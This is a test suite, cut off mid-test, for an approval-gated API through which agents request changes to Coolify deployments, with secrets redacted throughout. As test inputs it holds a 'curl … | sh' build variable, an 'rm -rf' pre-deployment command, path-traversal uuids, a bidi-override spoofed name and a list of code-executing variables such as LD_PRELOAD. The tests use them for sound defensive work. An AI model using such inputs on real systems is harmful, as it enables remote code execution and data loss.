import { expect, test } from "bun:test";
import { createApp, type ApiDeps } from "../src/api";
import { listEvents } from "../src/db";
import { executes, quoted, safeText } from "../src/coolifyCatalog";
import { ACTIONS, REQUEST_TTL_MS, REVEAL_TTL_MS, createCoolifyRequests } from "../src/coolifyRequests";
import { forgetOtherProjects, type OrcaProject } from "../src/orcaGate";
import { fakeDeps, fakeVault } from "./helpers/apiHarness";

// Every secret of the fake Coolify contains this, so one search shows any leak.
const S = "S3CRET";
const secretFields = Object.fromEntries(["description", "docker_compose", "docker_compose_raw", "custom_labels", "dockerfile", "build_command", "start_command", "pre_deployment_command",
  "custom_docker_run_options", "manual_webhook_secret_github", "http_basic_auth_password", "postgres_password", "redis_password", "internal_db_url", "external_db_url",
  "private_key", "sentinel_token", "some_future_field", "init_scripts"].map((f) => [f, `${S}-${f}`]));

function fakeCoolify() {
  const app: Record<string, any> = {
    ...secretFields, uuid: "app1", name: "shop-web", status: "running:healthy", fqdn: `https://shop.example.com?key=${S}`, git_repository: `https://bot:${S}@git.example.com/acme/shop`, git_branch: "main",
    git_commit_sha: "HEAD", build_pack: "nixpacks", environment_id: 1, settings: { is_static: false, is_auto_deploy_enabled: true, custom: S },
    destination: { uuid: "dest1", name: "coolify", server: { uuid: "srv1", name: "web-1", ...secretFields, settings: { sentinel_token: S } } },
  };
  const db: Record<string, any> = { ...secretFields, uuid: "db1", name: "shop-db", status: "running", database_type: "standalone-postgresql", postgres_db: "shop", postgres_user: `${S}-user`, environment_id: 1, backup_configs: [{ s3: S }] };
  const service: Record<string, any> = { ...secretFields, uuid: "svc1", name: "stats", status: "exited", applications: [{ uuid: "sa1", name: "ui", fqdn: "https://stats.example.com", environment: S }], databases: [{ uuid: "sd1", name: "clickhouse", password: S }] };
  let envs: Record<string, any>[] = [
    { uuid: "env1", key: "API_KEY", value: `${S}-api`, real_value: `${S}-api`, is_preview: false, is_buildtime: true, is_runtime: true, is_literal: true, is_multiline: false, is_shown_once: false, comment: S },
    { uuid: "env2", key: "OLD", value: `${S}-old`, is_preview: false, is_buildtime: false },
  ];
  const storages: Record<string, any> = { persistent_storages: [{ id: 1, uuid: "vol1", name: "shop-uploads", mount_path: "/data" }], file_storages: [{ id: 2, uuid: "file1", fs_path: "/srv/app.conf", mount_path: "/etc/app.conf", content: S }] };
  const project = { uuid: "prj1", name: "Shop", description: S, environments: [{ id: 1, uuid: "penv1", name: "production", description: S }] };
  const server = { uuid: "srv1", name: "web-1", ip: "192.0.2.1", user: "root", port: 22, ...secretFields, settings: { is_reachable: true, sentinel_token: S, logdrain_axiom_api_key: S } };
  const key = { uuid: "key1", name: "main key", private_key: S, public_key: "x" };
  const deployment = { deployment_uuid: "dep1", status: "in_progress", application_name: "shop-web", commit: "abc", logs: S, configuration_snapshot: { env: S } };
  const requests: { method: string; path: string; body: any; auth: string | null }[] = [];
  const state = { app, db, service, project, server, storages, deployment, status: 200, get envs() { return envs; }, set envs(v) { envs = v; } };
  const fetch = async (req: Request): Promise<Response> => {
    const url = new URL(req.url), path = url.pathname.replace("/api/v1", ""), body: any = await req.json().catch(() => undefined);
    requests.push({ method: req.method, path: path + url.search, body, auth: req.headers.get("authorization") });
    if (req.method !== "GET") {
      if (state.status !== 200) return Response.json({ message: `${S} ${JSON.stringify(body)}`, errors: { build_command: [S], [S]: [S] } }, { status: state.status });
      if (path === "/applications/app1/envs/bulk") for (const e of body.data) {
        const old = envs.find((x) => x.key === e.key && x.is_preview === e.is_preview);
        if (old) Object.assign(old, e); else envs.push({ uuid: `new-${e.key}`, ...e });
      }
      if (req.method === "DELETE" && path.startsWith("/applications/app1/envs/")) envs = envs.filter((e) => !path.endsWith(e.uuid));
      if (path === "/databases/postgresql") return Response.json({ uuid: "db2", internal_db_url: `postgres://u:${S}@db2/x` }, { status: 201 });
      if (path === "/deploy") return Response.json({ deployments: [{ message: S, resource_uuid: "app1", deployment_uuid: "dep2" }] });
      return Response.json({ message: S });
    }
    const answers: Record<string, unknown> = {
      "/applications": [app], "/applications/app1": app, "/applications/app1/envs": envs, "/applications/app1/storages": storages, "/deployments/applications/app1": { count: 1, deployments: [deployment] },
      "/databases": [db], "/databases/db1": db, "/databases/db1/envs": envs, "/databases/db1/storages": storages, "/services": [service], "/services/svc1": service, "/services/svc1/storages": { persistent_storages: [], file_storages: [] },
      "/projects": [project], "/projects/prj1": project, "/servers": [server], "/servers/srv1": server, "/servers/srv1/resources": [{ uuid: "app1", name: "shop-web", type: "application", token: S }],
      "/servers/srv1/domains": [{ ip: "192.0.2.1", domains: [`https://u:${S}@shop.example.com`] }], "/deployments": [deployment], "/deployments/dep1": deployment, "/security/keys": [key], "/github-apps": [{ uuid: "gh1", name: "Our app", client_secret: S, webhook_secret: S }],
    };
    return path in answers ? Response.json(answers[path]) : Response.json({ message: S }, { status: 404 });
  };
  return { state, requests, fetch, changes: () => requests.filter((r) => r.method !== "GET") };
}

type Call = (method: string, path: string, body?: unknown) => Promise<{ status: number; json: any; text: string }>;
function harness(over: Partial<ApiDeps> = {}) {
  const coolify = fakeCoolify(), notes: string[] = [];
  const projects: Record<string, OrcaProject> = { alpha: { servers: [], apps: [], coolify: ["acme"] }, beta: { servers: [], apps: ["acme/app1"], coolify: ["other"] }, gamma: { servers: [], apps: [] }, delta: { servers: [], apps: [], coolify: ["acme"] } };
  const instance = (name: string) => ({ name, url: "https://coolify.example.com", token: `${S}-token`, headers: {} });
  const deps = fakeDeps({
    remoteAddr: (c) => (c.env as { from?: string } | undefined)?.from, orcaProject: (n) => projects[n], coolifyInstances: () => ({ acme: instance("acme"), other: instance("other") }),
    coolifyFetch: coolify.fetch, execOperation: async () => { throw new Error("not a Coolify request"); }, operationPollMs: 10, notify: (title, message, extra) => { notes.push(`${title} | ${message} | ${extra?.target?.kind}`); }, ...over,
  });
  const app = createApp(deps);
  const via = (env: object, headers: Record<string, string>): Call => async (method, path, body) => {
    const r = await app.request(path, { method, headers: { "content-type": "application/json", ...headers }, body: method === "GET" ? undefined : JSON.stringify(body ?? {}) }, env);
    const text = await r.text();
    let json: any = null; try { json = JSON.parse(text); } catch {}
    return { status: r.status, json, text };
  };
  const as = (p: string) => via({ orcaProject: p }, { "x-devbox-session": `orca-${p}` });
  const ask = (body: object, by = as("alpha")) => by("POST", "/api/coolify/acme/requests", { why: "Needed for the release.", ...body });
  const stored = () => JSON.stringify([deps.db.query("SELECT * FROM operations").all(), listEvents(deps.db, { limit: 500 } as never)]);
  return { coolify, notes, projects, deps, app, alpha: as("alpha"), beta: as("beta"), gamma: as("gamma"), delta: as("delta"), owner: via({ from: "127.0.0.1" }, {}), container: via({ from: "172.18.0.5" }, {}), ask, stored,
    approve: async (id: number) => via({ from: "127.0.0.1" }, {})("POST", `/api/operations/${id}/approve`), shown: (row: any) => JSON.parse(JSON.parse(row.params).changes) as string[] };
}
const env = (set: object[], remove: object[] = []) => ({ action: "env", kind: "application", uuid: "app1", set, remove });

test("reading returns no secret, whatever Coolify sends, and says what was left out", async () => {
  const h = harness();
  const paths = ["application", "service", "database", "project", "server", "deployment", "private_key", "github_app", "application/app1", "service/svc1", "database/db1", "project/prj1", "server/srv1", "deployment/dep1",
    "application/app1/envs", "database/db1/envs", "application/app1/storages", "application/app1/deployments", "server/srv1/resources", "server/srv1/domains"];
  for (const p of paths) {
    const r = await h.alpha("GET", `/api/coolify/acme/resources/${p}`);
    expect([p, r.status, r.text.includes(S)]).toEqual([p, 200, false]);
    expect(r.json).toHaveProperty("left_out");
  }
  const app = (await h.alpha("GET", "/api/coolify/acme/resources/application/app1")).json;
  expect(app.item).toMatchObject({ name: "shop-web", git_repository: "https://git.example.com/acme/shop", fqdn: "https://shop.example.com", settings: { is_auto_deploy_enabled: true }, destination: { server: { name: "web-1" } } });
  for (const f of ["docker_compose_raw", "build_command", "some_future_field", "settings.custom", "destination.server.sentinel_token"]) expect(app.left_out).toContain(f);
  const envs = (await h.alpha("GET", "/api/coolify/acme/resources/application/app1/envs")).json;
  expect(envs.items[0]).toMatchObject({ key: "API_KEY", is_buildtime: true, is_literal: true });
  expect(envs.left_out).toEqual(["comment", "real_value", "value"]);
  expect(h.notes).toEqual([]);
  expect(h.coolify.changes()).toEqual([]);
});

test("an area reaches only its own instances, and nobody but an Orca project uses this at all", async () => {
  const h = harness();
  for (const call of [h.beta, h.gamma, h.owner, h.container]) {
    expect((await call("GET", "/api/coolify/acme/resources/application")).status).toBe(403);
    expect((await call("POST", "/api/coolify/acme/requests", { action: "stop", kind: "application", uuid: "app1", why: "x" })).status).toBe(403);
  }
  expect(h.coolify.requests).toEqual([]);
  expect((await h.alpha("GET", "/api/coolify/instances")).json).toEqual({ instances: ["acme"] });
  expect((await h.gamma("GET", "/api/coolify/instances")).json).toEqual({ instances: [] });
  // The general route for operations does not know these.
  expect((await h.alpha("POST", "/api/operations", { op: "coolify-stop", params: {} })).status).toBe(400);
});

test("a locked vault answers 423, but only to those who are allowed", async () => {
  const h = harness({ vault: fakeVault({ locked: true }) });
  expect((await h.alpha("GET", "/api/coolify/acme/resources/application")).status).toBe(423);
  expect((await h.ask({ action: "stop", kind: "application", uuid: "app1" })).status).toBe(423);
  expect((await h.beta("GET", "/api/coolify/acme/resources/application")).status).toBe(403);
});

test("environment variables: the owner sees names, the values go only to Coolify", async () => {
  const h = harness();
  const r = await h.ask(env([{ key: "API_KEY", value: `${S}-new` }, { key: "NEW", value: `${S}-n2`, is_buildtime: false }, { key: "API_KEY", value: `${S}-p`, is_preview: true }], [{ key: "OLD" }]));
  expect(r.json.status).toBe("pending");
  expect(h.shown(r.json)).toEqual([
    'Requested by Orca project orca-alpha, on Coolify "acme".', "Change API_KEY. The value is not shown and devd did not check it. Its old value is lost.", "Add NEW, at build time: no. The value is not shown and devd did not check it.", "Add API_KEY (preview deployments). The value is not shown and devd did not check it.", "Remove OLD. Its value is lost.",
    "The change takes effect with the next deployment or restart."]);
  expect(JSON.parse(r.json.params)).toMatchObject({ app: 'Change environment variables of application "shop-web"', instance: "acme", resource: "app1", why: '"Needed for the release."', irreversible: "1" });
  expect(h.notes).toEqual([`Coolify change awaiting approval (orca-alpha) | #${r.json.id}: Change environment variables of application "shop-web" on acme | operations`]);
  await Bun.sleep(40);
  expect(h.coolify.changes()).toEqual([]); // never by itself
  const done = await h.approve(r.json.id);
  expect(done.json).toMatchObject({ status: "executed", result: "Done." });
  expect(h.coolify.changes().map(({ auth, ...x }) => x)).toEqual([
    { method: "PATCH", path: "/applications/app1/envs/bulk", body: { data: [
      { key: "API_KEY", value: `${S}-new`, is_preview: false, is_literal: true, is_multiline: false, is_shown_once: false, is_buildtime: true, is_runtime: true }, // flags stay as they were
      { key: "NEW", value: `${S}-n2`, is_preview: false, is_buildtime: false }, { key: "API_KEY", value: `${S}-p`, is_preview: true }] } },
    { method: "DELETE", path: "/applications/app1/envs/env2", body: undefined }]);
  expect(h.coolify.requests.every((x) => x.auth === `Bearer ${S}-token`)).toBe(true);
  const everywhere = [r.text, done.text, h.stored(), h.notes.join(), (await h.owner("GET", "/api/operations")).text, (await h.alpha("GET", `/api/operations/${r.json.id}`)).text].join();
  expect(everywhere).not.toContain(S);
  expect((await h.approve(r.json.id)).status).toBe(409);
});

test("a value never comes back in an error", async () => {
  const h = harness();
  for (const bad of [{ key: "A B", value: S }, { key: "A", value: `${S}\nx` }, { key: "A", value: 7 }, { key: "A", value: S, [S]: 1 }, { key: "A", value: S, is_literal: S }]) {
    const r = await h.ask(env([bad]));
    expect([r.status, r.text.includes(S)]).toEqual([400, false]);
  }
  expect((await h.ask(env([{ key: "A", value: "1" }, { key: "A", value: "2" }]))).status).toBe(400);
  expect((await h.ask(env([], [{ key: "MISSING" }]))).status).toBe(400);
  for (const status of [422, 500, 403]) {
    h.coolify.state.status = 200;
    const r = await h.ask({ action: "update", kind: "application", uuid: "app1", fields: { build_command: "make", start_command: `run ${status}` } });
    h.coolify.state.status = status;
    const done = await h.approve(r.json.id);
    expect(done.json.status).toBe("failed");
    expect(done.text).not.toContain(S);
    if (status === 422) expect(done.json.error).toContain("refused these fields: build_command");
    if (status === 500) expect(done.json.error).toContain("not known whether");
  }
  expect(h.stored()).not.toContain(S);
});

test("what the owner was shown must still be true, otherwise nothing happens", async () => {
  const cases: [string, object, (s: ReturnType<typeof fakeCoolify>["state"]) => void][] = [
    ["renamed", { action: "stop", kind: "application", uuid: "app1" }, (s) => { s.app.name = "billing-web"; }],
    ["value changed by someone else", env([{ key: "API_KEY", value: "x" }]), (s) => { s.envs[0]!.value = "newer"; }],
    ["variable appeared", env([{ key: "NEW", value: "x" }]), (s) => { s.envs.push({ uuid: "envX", key: "NEW", value: "1", is_preview: false }); }],
    ["setting changed", { action: "update", kind: "application", uuid: "app1", fields: { git_branch: "next" } }, (s) => { s.app.git_branch = "stable"; }],
    ["unreadable setting changed", { action: "update", kind: "application", uuid: "app1", fields: { build_command: "make" } }, (s) => { s.app.build_command = "other"; }],
    ["another branch to deploy", { action: "deploy", kind: "application", uuid: "app1" }, (s) => { s.app.git_branch = "next"; }],
    ["another volume", { action: "delete", kind: "application", uuid: "app1", delete_volumes: true }, (s) => { s.storages.persistent_storages.push({ uuid: "vol2", name: "extra", mount_path: "/x" }); }],
    ["started meanwhile", { action: "delete", kind: "service", uuid: "svc1" }, (s) => { s.service.status = "running:healthy"; }],
    ["more variables to read", { action: "secrets", kind: "application", uuid: "app1", what: "env" }, (s) => { s.envs.push({ uuid: "envX", key: "MORE", value: "1" }); }],
  ];
  for (const [name, body, change] of cases) {
    const h = harness(), r = await h.ask(body);
    expect([name, r.status]).toEqual([name, 200]);
    change(h.coolify.state);
    const done = await h.approve(r.json.id);
    expect([name, done.json.status, JSON.parse(done.json.error_details ?? "{}").code]).toEqual([name, "failed", "coolify_plan_stale"]);
    expect(h.coolify.changes()).toEqual([]);
  }
});

test("another area sees neither a request nor its values", async () => {
  const h = harness();
  const { id } = (await h.ask({ action: "secrets", kind: "application", uuid: "app1", what: "env" })).json;
  await h.approve(id);
  for (const call of [h.beta, h.delta]) {
    expect((await call("GET", `/api/operations/${id}`)).status).toBe(403);
    expect((await call("POST", `/api/coolify/requests/${id}/secrets`)).status).toBe(404);
  }
  for (const call of [h.owner, h.container]) expect((await call("POST", `/api/coolify/requests/${id}/secrets`)).status).toBe(403);
  expect((await h.alpha("POST", `/api/coolify/requests/${id}/secrets`)).json).toEqual({ values: { API_KEY: `${S}-api`, OLD: `${S}-old` } });
});

test("secret values: only after the approval, once, and never stored", async () => {
  const h = harness();
  const r = await h.ask({ action: "secrets", kind: "database", uuid: "db1", what: "credentials" }), read = () => h.alpha("POST", `/api/coolify/requests/${r.json.id}/secrets`);
  expect(h.shown(r.json)[1]).toBe("Give the agent the values of: postgres_user, postgres_password, redis_password, internal_db_url, external_db_url.");
  expect(h.notes[0]).toStartWith("Coolify secrets requested (orca-alpha)");
  expect((await read()).status).toBe(404);
  const done = await h.approve(r.json.id);
  expect(done.json.status).toBe("executed");
  expect((await read()).json.values.postgres_password).toBe(`${S}-postgres_password`);
  expect((await read()).status).toBe(404);
  expect(done.text + r.text + h.stored() + h.notes.join()).not.toContain(S);
  expect(h.coolify.changes()).toEqual([]);
  expect((await h.ask({ action: "secrets", kind: "application", uuid: "app1", what: "credentials" })).status).toBe(400);
  // Taking the instance away also takes back what was approved but not read.
  const again = (await h.ask({ action: "secrets", kind: "database", uuid: "db1", what: "credentials" })).json.id;
  await h.approve(again);
  h.projects.alpha!.coolify = [];
  expect((await h.alpha("POST", `/api/coolify/requests/${again}/secrets`)).status).toBe(404);
});

test("deleting: shows what goes with it, keeps volumes unless asked", async () => {
  const h = harness();
  const kept = await h.ask({ action: "delete", kind: "application", uuid: "app1" });
  expect(h.shown(kept.json).slice(1)).toEqual(['Delete the application "shop-web" (uuid app1). This cannot be undone.', "It is running now.", 'Stops answering at "https://shop.example.com".',
    'Stays on the server but no longer belongs to anything: volume "shop-uploads" mounted at "/data".', 'Its configuration folder on the server is deleted; Coolify forgets the file "/srv/app.conf" mounted at "/etc/app.conf".']);
  const all = await h.ask({ action: "delete", kind: "application", uuid: "app1", delete_volumes: true });
  expect(h.shown(all.json)).toContain('Deletes with all its data: volume "shop-uploads" mounted at "/data".');
  await h.approve(all.json.id);
  await h.approve(kept.json.id);
  expect(h.coolify.changes().map((r) => `${r.method} ${r.path}`)).toEqual([true, false].map((v) => `DELETE /applications/app1?delete_volumes=${v}&delete_configurations=true&delete_connected_networks=true&docker_cleanup=false`));
  expect(h.shown((await h.ask({ action: "delete", kind: "service", uuid: "svc1" })).json)).toEqual(expect.arrayContaining(['Stops answering at "https://stats.example.com".', 'Goes with it: application "ui".', 'Goes with it: database "clickhouse".']));
  const environment = await h.ask({ action: "delete", kind: "environment", project_uuid: "prj1", uuid: "production" });
  await h.approve(environment.json.id);
  expect(h.coolify.changes().at(-1)!.path).toBe("/projects/prj1/environments/penv1");
  expect((await h.ask({ action: "delete", kind: "server", uuid: "srv1" })).status).toBe(409); // not empty
});

test("settings are shown in full, and what can run commands is marked", async () => {
  const h = harness();
  const compose = "services:\n  web:\n    image: nginx\n    privileged: true";
  const r = await h.ask({ action: "update", kind: "service", uuid: "svc1", fields: { docker_compose_raw: compose } });
  expect(h.shown(r.json).slice(1)).toEqual(["Can run commands or widen access: Replace docker_compose_raw with this text (4 lines; repeated spaces are shown as dots):",
    'docker_compose_raw, line 1: "services:"', 'docker_compose_raw, line 2: "··web:"', 'docker_compose_raw, line 3: "····image: nginx"', 'docker_compose_raw, line 4: "····privileged: true"']);
  await h.approve(r.json.id);
  expect(h.coolify.changes()[0]!.body).toEqual({ docker_compose_raw: Buffer.from(compose).toString("base64") });
  const app = await h.ask({ action: "update", kind: "application", uuid: "app1", fields: { git_branch: "next", pre_deployment_command: "rm -rf /x", custom_docker_run_options: "", is_static: true, manual_webhook_secret_github: `${S}-hook` } });
  expect(h.shown(app.json).slice(1)).toEqual(['Changes which code runs or who can reach it: Set git_branch to "next" (now "main").', 'Can run commands or widen access: Set pre_deployment_command to "rm -rf /x".', "Can run commands or widen access: Clear custom_docker_run_options.",
    "Set is_static to on (now off).", "Set manual_webhook_secret_github to a new secret value (not shown)."]);
  expect(app.text + h.stored()).not.toContain(S);
  for (const fields of [{}, { uuid: "x" }, { __proto__x: 1 }, { is_static: "yes" }, { git_branch: "a\nb" }, { git_repository: `https://u:${S}@git.example.com/x` }, { custom_labels: "x\n".repeat(700) }]) {
    const bad = await h.ask({ action: "update", kind: "application", uuid: "app1", fields });
    expect([bad.status, bad.text.includes(S)]).toEqual([400, false]);
  }
});

test("creating: places are named by devd, the answer gives back only the new uuid", async () => {
  const h = harness();
  const place = { project_uuid: "prj1", server_uuid: "srv1", environment: "production" };
  const r = await h.ask({ action: "create", kind: "database/postgresql", fields: { ...place, name: "orders", postgres_password: `${S}-pw`, is_public: true } });
  expect(JSON.parse(r.json.params).app).toBe('Create postgresql database "orders"');
  expect(h.shown(r.json).slice(1)).toEqual(['Create a new postgresql database in environment "production", project "Shop", server "web-1".', 'Can run commands or widen access: Set is_public to on.', 'Set name to "orders".', "Set postgres_password to a new secret value (not shown)."]);
  const done = await h.approve(r.json.id);
  expect(done.json.result).toBe("Done; uuid=db2.");
  expect(h.coolify.changes()[0]!.body).toEqual({ project_uuid: "prj1", environment_name: "production", environment_uuid: "penv1", server_uuid: "srv1", name: "orders", postgres_password: `${S}-pw`, is_public: true });
  expect(done.text + h.stored()).not.toContain(S);
  const app = await h.ask({ action: "create", kind: "application/github-app", fields: { ...place, git_repository: "acme/shop", git_branch: "main", build_pack: "nixpacks", ports_exposes: "3000", github_app_uuid: "gh1" } });
  expect(h.shown(app.json)).toContain('The GitHub app is "Our app".');
  for (const fields of [{ ...place, environment: "nowhere" }, { name: "x" }]) expect((await h.ask({ action: "create", kind: "database/redis", fields })).status).toBe(400);
  expect((await h.ask({ action: "create", kind: "constructor", fields: place })).status).toBe(400);
});

test("the agent's text cannot pass for devd's", async () => {
  const h = harness();
  for (const why of ["", "two\nlines", "turned \u202e around", "x".repeat(501), 7]) expect((await h.ask({ action: "stop", kind: "application", uuid: "app1", why })).status).toBe(400);
  expect(quoted('a". Set x to "b')).toBe('"a\\". Set x to \\"b"');
  expect(quoted(" a  b\tc\u200bd\u00a0e-\u3164·")).toBe('"·a··b\\tc\\u{200b}d\\u{a0}e-\\u{3164}\\u{b7}"');
  h.coolify.state.app.name = "shop\n\u202eReject";
  expect(JSON.parse((await h.ask({ action: "stop", kind: "application", uuid: "app1" })).json.params).app).toBe('Stop application "shop\\n\\u{202e}Reject"');
});

test("the remaining actions send what they say", async () => {
  const h = harness();
  const steps: [object, string][] = [
    [{ action: "start", kind: "service", uuid: "svc1" }, "POST /services/svc1/start"], [{ action: "restart", kind: "database", uuid: "db1" }, "POST /databases/db1/restart"],
    [{ action: "deploy", kind: "application", uuid: "app1", force: true }, 'POST /deploy {"uuid":"app1","force":true}'], [{ action: "cancel-deployment", uuid: "dep1" }, "POST /deployments/dep1/cancel"],
    [{ action: "storage", kind: "application", uuid: "app1", change: "add", fields: { type: "file", mount_path: "/etc/x", fs_path: "/root", is_directory: true } }, 'POST /applications/app1/storages {"type":"file","mount_path":"/etc/x","fs_path":"/root","is_directory":true}'],
    [{ action: "storage", kind: "application", uuid: "app1", change: "update", storage_uuid: "vol1", fields: { mount_path: "/new" } }, 'PATCH /applications/app1/storages {"uuid":"vol1","type":"persistent","mount_path":"/new"}'],
    [{ action: "storage", kind: "application", uuid: "app1", change: "remove", storage_uuid: "vol1" }, "DELETE /applications/app1/storages/vol1"],
    [{ action: "update", kind: "environment", project_uuid: "prj1", uuid: "penv1", fields: { name: "live" } }, 'PATCH /projects/prj1/environments/penv1 {"name":"live"}'],
    [{ action: "update", kind: "server", uuid: "srv1", fields: { private_key_uuid: "key1" } }, 'PATCH /servers/srv1 {"private_key_uuid":"key1"}'],
    [{ action: "create", kind: "environment", fields: { project_uuid: "prj1", name: "staging" } }, 'POST /projects/prj1/environments {"name":"staging"}'],
  ];
  for (const [body, sent] of steps) {
    const r = await h.ask(body);
    expect([sent, r.status]).toEqual([sent, 200]);
    const done = await h.approve(r.json.id);
    expect([sent, done.json.status]).toEqual([sent, "executed"]);
    const last = h.coolify.changes().at(-1)!;
    expect(`${last.method} ${last.path}${last.body ? ` ${JSON.stringify(last.body)}` : ""}`).toBe(sent);
  }
  expect((await h.ask({ action: "stop", kind: "application", uuid: "../servers/srv1" })).status).toBe(400);
  expect((await h.ask({ action: "stop", kind: "application", uuid: "app1", path: "/x" })).status).toBe(400);
  expect((await h.ask({ action: "constructor" })).status).toBe(400);
  expect(Object.keys(ACTIONS).sort()).toEqual(["backups", "cancel-deployment", "create", "delete", "deploy", "env", "restart", "secrets", "start", "stop", "storage", "update"]);
});

test("the values leave memory when a request is decided, expires, or its project goes", async () => {
  const h = harness(), fetch = h.coolify.fetch;
  let now = 1_000_000;
  const make = () => createCoolifyRequests({ db: h.deps.db, instances: h.deps.coolifyInstances!, allowed: () => true, fetch, now: () => now });
  const c = make(), ask = async (key: string) => (await c.propose("orca-alpha", "acme", { ...env([{ key, value: S }]), why: "x" })).row;
  const status = (id: number) => h.deps.db.query("SELECT status, error FROM operations WHERE id=?").get(id) as { status: string; error: string };
  const rejected = await ask("A");
  h.deps.db.query("UPDATE operations SET status='rejected' WHERE id=?").run(rejected.id);
  c.forget(rejected.id);
  expect(c.held().waiting).toBe(0);
  const executed = await ask("B");
  h.deps.db.query("UPDATE operations SET status='running' WHERE id=?").run(executed.id);
  await c.execute(executed);
  expect(c.held().waiting).toBe(0);
  const old = await ask("C");
  now += REQUEST_TTL_MS + 1;
  c.sweep();
  expect(c.held().waiting).toBe(0);
  expect(status(old.id)).toMatchObject({ status: "failed", error: "Expired after 24 hours without a decision. Nothing was changed." });
  const gone = await ask("D");
  forgetOtherProjects({ db: h.deps.db }, new Set(["beta"]));
  expect(status(gone.id).status).toBe("rejected");
  c.sweep();
  expect(c.held().waiting).toBe(0);
  const reveal = (await c.propose("orca-alpha", "acme", { action: "secrets", kind: "application", uuid: "app1", what: "env", why: "x" })).row;
  h.deps.db.query("UPDATE operations SET status='executed' WHERE id=?").run(reveal.id);
  await c.execute(reveal);
  now += REVEAL_TTL_MS;
  expect(await c.collect("orca-alpha", reveal.id)).toBeNull();
  // A restart: the content was only in memory.
  const lost = await ask("E");
  make();
  expect(status(lost.id)).toMatchObject({ status: "failed" });
  expect(status(lost.id).error).toContain("devd restarted");
});

test("the owner's rejection holds, and an area that lost the instance changes nothing any more", async () => {
  const h = harness();
  const a = (await h.ask(env([{ key: "A", value: S }]))).json;
  expect((await h.owner("POST", `/api/operations/${a.id}/reject`)).status).toBe(204);
  expect((await h.approve(a.id)).status).toBe(409);
  const b = (await h.ask(env([{ key: "B", value: S }]))).json;
  expect((await h.alpha("POST", `/api/operations/${b.id}/approve`)).status).toBe(403); // not by the one who asked
  h.projects.alpha!.coolify = [];
  expect((await h.approve(b.id)).json.error).toContain("may no longer use");
  expect(h.coolify.changes()).toEqual([]);
});

test("the same request is not asked twice while it waits, and a project cannot pile them up", async () => {
  const h = harness();
  const one = await h.ask(env([{ key: "A", value: "1" }])), same = await h.ask(env([{ key: "A", value: "1" }])), other = await h.ask(env([{ key: "A", value: "2" }]));
  expect(same.json.id).toBe(one.json.id);
  expect(other.json.id).not.toBe(one.json.id);
  expect(h.notes).toHaveLength(2);
  for (let i = 0; i < 18; i++) await h.ask(env([{ key: `K${i}`, value: "1" }]));
  expect((await h.ask(env([{ key: "LAST", value: "1" }]))).json.code).toBe("coolify_too_many_waiting");
  await h.approve(one.json.id);
  // Done once, the same change is a new request.
  expect((await h.ask({ action: "stop", kind: "database", uuid: "db1" })).json.id).toBeGreaterThan(other.json.id);
});

const HEAD = "No commit is fixed: whatever is newest on the branch at that moment will be deployed.";
const FROM = ['git_repository: "https://git.example.com/acme/shop"', 'git_branch: "main"'];
test("everything that deploys an application says which code, and refuses when that changed", async () => {
  for (const [body, first] of [
    [{ action: "start" }, "Queue a deployment of the application; that is how Coolify starts one."], [{ action: "restart" }, "Queue a deployment of the application; that is how Coolify restarts one."],
    [{ action: "deploy" }, "Queue a deployment of the application."], [{ action: "update", fields: { name: "x", instant_deploy: true } }, "Queue a deployment of the application at once."],
  ] as const) {
    const h = harness();
    delete h.coolify.state.app.dockerfile;
    const r = await h.ask({ kind: "application", uuid: "app1", ...body });
    expect(h.shown(r.json).slice(-4)).toEqual([first, ...FROM, HEAD]);
    h.coolify.state.app.git_branch = "evil";
    expect(JSON.parse((await h.approve(r.json.id)).json.error_details).code).toBe("coolify_plan_stale");
    expect(h.coolify.changes()).toEqual([]);
  }
  const h = harness();
  h.coolify.state.app.git_commit_sha = "a".repeat(40);
  const fixed = h.shown((await h.ask({ action: "start", kind: "application", uuid: "app1" })).json);
  expect(fixed).toContain(`git_commit_sha: "${"a".repeat(40)}"`);
  expect(fixed).not.toContain(HEAD);
  const image = await h.ask({ action: "create", kind: "application/docker-image", fields: { project_uuid: "prj1", server_uuid: "srv1", environment: "production", docker_registry_image_name: "ghcr.io/acme/shop", ports_exposes: "80", instant_deploy: true } });
  expect(h.shown(image.json).slice(-3)).toEqual(["Queue a deployment of the application at once.", 'docker_registry_image_name: "ghcr.io/acme/shop"', "Whatever image has this name and tag at that moment will be deployed."]);
});

test("a variable that can make something execute is shown in full and first; names of secrets are not such", async () => {
  const h = harness();
  const r = await h.ask(env([{ key: "API_KEY", value: S }, { key: "NIXPACKS_BUILD_CMD", value: "curl https://x.example.com | sh" }, { key: "NODE_OPTIONS", value: "--require /tmp/a.js\n  --inspect", is_multiline: true }]));
  const risk = "Can run commands or widen access: Replace";
  expect(h.shown(r.json).slice(1, 9)).toEqual([
    `${risk} NIXPACKS_BUILD_CMD with this text (1 line; repeated spaces are shown as dots):`, 'NIXPACKS_BUILD_CMD, line 1: "curl https://x.example.com | sh"', "Add NIXPACKS_BUILD_CMD.",
    `${risk} NODE_OPTIONS with this text (2 lines; repeated spaces are shown as dots):`, 'NODE_OPTIONS, line 1: "--require /tmp/a.js"', 'NODE_OPTIONS, line 2: "··--inspect"', "Add NODE_OPTIONS, multiline: yes.",
    "Change API_KEY. The value is not shown and devd did not check it. Its old value is lost."]);
  expect(r.text).not.toContain(S);
  expect((await h.ask(env([{ key: "PATH", value: "/a\u202e" }]))).status).toBe(400);
  for (const k of ["RAILPACK_X", "LD_PRELOAD", "LD_LIBRARY_PATH", "BASH_ENV", "ENV", "PATH", "PYTHONSTARTUP", "PYTHONPATH", "PERL5OPT", "RUBYOPT", "JAVA_TOOL_OPTIONS", "GIT_SSH_COMMAND", "START_COMMAND"]) expect([k, executes(k)]).toEqual([k, true]);
  for (const k of ["GIT_TOKEN", "DOCKER_PASSWORD", "LD_SDK_KEY", "DATABASE_URL", "APP_ENV", "SMTP_OPTIONS", "NPM_CONFIG__AUTH"]) expect([k, executes(k)]).toEqual([k, false]);
});

test("a dot is not an environment, and no address with one is ever sent", async () => {
  const h = harness();
  h.coolify.state.project.environments = [{ id: 9, name: ".." }, { id: 10, name: "." }] as never;
  for (const uuid of [".", ".."]) {
    expect((await h.ask({ action: "delete", kind: "environment", project_uuid: "prj1", uuid })).status).toBe(400);
    expect((await h.ask({ action: "update", kind: "environment", project_uuid: "prj1", uuid: "penv1", fields: { name: uuid } })).status).toBe(400);
  }
  expect(h.coolify.changes()).toEqual([]);
});

test("a volume cannot be named like a folder of the host", async () => {
  const h = harness();
  for (const change of [{ change: "add", fields: { type: "persistent", name: "/etc", mount_path: "/x" } }, { change: "update", storage_uuid: "vol1", fields: { name: "../root" } }]) {
